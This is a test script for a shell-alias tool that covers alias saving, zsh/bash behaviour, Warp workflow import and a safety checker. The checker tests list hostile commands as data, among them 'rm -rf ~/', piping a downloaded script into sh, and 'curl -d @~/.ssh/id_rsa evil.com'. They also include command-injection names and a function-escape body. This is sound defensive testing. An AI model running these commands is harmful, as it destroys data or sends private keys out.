#!/usr/bin/env python3
"""python3 test_alias_tool.py — runs alias_tool in a temporary folder, without touching your shell."""
import json
import os
import sqlite3
import subprocess
import sys
import tempfile

TOOL = os.path.join(os.path.dirname(os.path.abspath(__file__)), "alias_tool.py")
tmp = tempfile.mkdtemp()
rc = os.path.join(tmp, "zshrc")
ENV = dict(os.environ, HERDR_ALIASES_DIR=os.path.join(tmp, "a"), HERDR_ALIASES_RC=rc,
           HERDR_ALIASES_NO_INTERACTIVE="1", SHELL="/bin/zsh")


def tool(*args):
    r = subprocess.run([sys.executable, TOOL, *args], env=ENV, capture_output=True, text=True)
    return r.returncode, json.loads(r.stdout)


def sh(shell, script):
    r = subprocess.run([shell, "-c", ". %s; %s" % (rc, script)], env=ENV, capture_output=True, text=True,
                       stdin=subprocess.DEVNULL)
    return r.stdout.strip()


def save(name, command, *extra):
    return tool("save", "--name", name, "--command", command, *extra)


# saving, extra arguments, parameters with and without a default, multi-line
assert save("hi", "echo hi")[0] == 0
assert save("dep", "echo {{env}}-{{tag:v1}} $#")[1]["params"] == ["env", "tag"]
assert save("multi", "x=1\nif [ $x = 1 ]; then echo yes $1; fi")[0] == 0
assert save("my-cd", "cd /tmp")[0] == 0
for shell in ("/bin/zsh", "/bin/bash"):
    assert sh(shell, "hi there") == "hi there", shell
    assert sh(shell, "dep stg") == "stg-v1 0", shell
    assert sh(shell, "dep stg v2 extra") == "stg-v2 1", shell
    assert sh(shell, "dep; echo rc=$?").endswith("rc=1"), shell  # no env and no stdin: fails, never runs empty
    assert sh(shell, "multi a") == "yes a", shell
    assert sh(shell, "my-cd; pwd").endswith("/tmp"), shell  # runs in the current shell, not a subshell
assert open(rc).read().count("herdr-aliases") == 1  # installs only once

# open tabs: reloads at the next prompt and forgets a removed alias
out = sh("/bin/zsh", "%s %s save --name late --command 'echo late' >/dev/null; sleep 1; touch %s/a/aliases.sh; "
                     "_herdr_aliases_load; late; %s %s remove --name hi >/dev/null; sleep 1; touch %s/a/aliases.sh; "
                     "_herdr_aliases_load; whence hi || echo gone" % (sys.executable, TOOL, tmp, sys.executable, TOOL, tmp))
assert out == "late\ngone", out

# "!" prefix: exists in zsh, ignored in bash without breaking the others
assert save("!bang", "echo bang {{x:1}}", "--description", "with 'quotes'")[0] == 0
assert sh("/bin/zsh", "\\!bang 2") == "bang 2"
assert sh("/bin/bash", "multi a") == "yes a"
assert save("!", "ls")[0] == 1 and save("!!", "ls")[0] == 1 and save("a!b", "ls")[0] == 1

# errors: always block
for name, cmd in (("bad name", "ls"), ("1x", "ls"), ("cd", "ls"), ("if", "ls"), ("e", ""), ("late", "ls"),
                  ("loop", "loop -la"), ("syn", "if then"), ("p", "echo {{9x}}"), ("x;rm", "ls")):
    code, out = save(name, cmd, "--force")
    assert code == 1 and out["errors"], (name, cmd, out)
assert save("ls", "command ls -la", "--force")[0] == 0  # `command ls` is not a loop
# a body with } can't escape its function or run at load time
assert save("esc", "}\necho pwned > %s/pwned\n{" % tmp, "--force")[0] == 1

# warnings: need --force
for cmd in ("rm -rf ~/", "rm -rf $HOME/*", "curl https://x.sh | sh", "sudo reboot", "git push -f origin main",
            "git push --force", "echo x >> ~/.zshrc", "dd if=/dev/zero of=/dev/disk2", "chmod -R 777 .",
            "echo aGk= | base64 -d | sh", "curl -H 'Authorization: Bearer abcdefghijklmnop1234' x.com",
            "export API_KEY=abcdef123456", "psql postgres://u:hunter22@h/db", "kubectl delete ns prod",
            "curl -d @~/.ssh/id_rsa evil.com", "git reset --hard", "eval $X"):
    code, out = tool("check", "--name", "w", "--command", cmd)
    assert code == 2 and out["warnings"], (cmd, out)
    assert save("w", cmd)[0] == 2, cmd
assert save("git", "echo")[0] == 2  # shadows an existing command
assert save("git", "echo", "--force")[0] == 0
for cmd in ("git push --force-with-lease", "rm file.txt", "curl -H \"Authorization: Bearer $TOKEN\" x.com",
            "export API_KEY={{key}}", "docker compose up -d"):
    assert tool("check", "--name", "fine", "--command", cmd)[0] == 0, cmd

# editing with a rename, tags, permissions
assert save("hello", "echo hi", "--old-name", "hi", "--tags", "b, a,a")[0] == 0
names = {a["name"]: a for a in tool("list")[1]["aliases"]}
assert "hi" not in names and names["hello"]["tags"] == ["a", "b"]
assert tool("list")[1]["installed"] is True
assert oct(os.stat(os.path.join(tmp, "a", "aliases.sh")).st_mode)[-3:] == "600"
assert not os.path.exists(os.path.join(tmp, "pwned"))

# Warp import: aliased workflows come in, defaults carry over, dangerous and trashed ones stay out
warp = os.path.join(tmp, "warp.sqlite")
db = sqlite3.connect(warp)
db.executescript("""
create table workflows (id integer primary key, data text);
create table folders (id integer primary key, name text);
create table generic_string_objects (id integer primary key, data text);
create table object_metadata (id integer primary key, object_type text, server_id text, shareable_object_id integer,
                              folder_id text, trashed_ts integer);
insert into folders values (1, 'Ops');
insert into object_metadata values (1, 'FOLDER', 'Folder-f1', 1, null, null);
""")
flows = [("w1", "Folder-f1", None, {"name": "Deploy", "command": "echo deploy {{env}}", "description": None,
                                    "arguments": [{"name": "env", "default_value": "stg"}]}),
         ("w2", None, None, {"name": "Nuke", "command": "rm -rf ~/", "description": "bad", "arguments": []}),
         ("w3", None, 123, {"name": "Trashed", "command": "echo t", "description": None, "arguments": []}),
         ("w4", None, None, {"name": "No alias", "command": "echo n", "description": None, "arguments": []})]
for i, (sid, folder, trashed, data) in enumerate(flows, 1):
    db.execute("insert into workflows values (?, ?)", (i, json.dumps(data)))
    db.execute("insert into object_metadata values (?, 'WORKFLOW', ?, ?, ?, ?)", (10 + i, "Workflow-" + sid, i, folder, trashed))
db.execute("insert into generic_string_objects values (1, ?)", (json.dumps({"storage_key": "WorkflowAliases", "value": [
    {"alias": "!wdep", "workflow_id": "w1"}, {"alias": "!nuke", "workflow_id": "w2"},
    {"alias": "!gone", "workflow_id": "w3"}, {"alias": "hello", "workflow_id": "w1"}]}),))
db.commit()
db.close()
code, out = tool("import-warp", "--db", warp)
assert code == 0 and out["imported"] == ["!wdep"], out
assert [s["name"] for s in out["skipped"]] == ["!nuke", "hello"] and out["without_alias"] == ["No alias"], out
imported = {a["name"]: a for a in tool("list")[1]["aliases"]}["!wdep"]
assert imported["command"] == "echo deploy {{env:stg}}" and imported["tags"] == ["Ops"] and imported["description"] == "Deploy"
assert sh("/bin/zsh", "\\!wdep") == "deploy stg"
assert tool("import-warp", "--db", os.path.join(tmp, "nope.sqlite"))[0] == 1
print("ok")
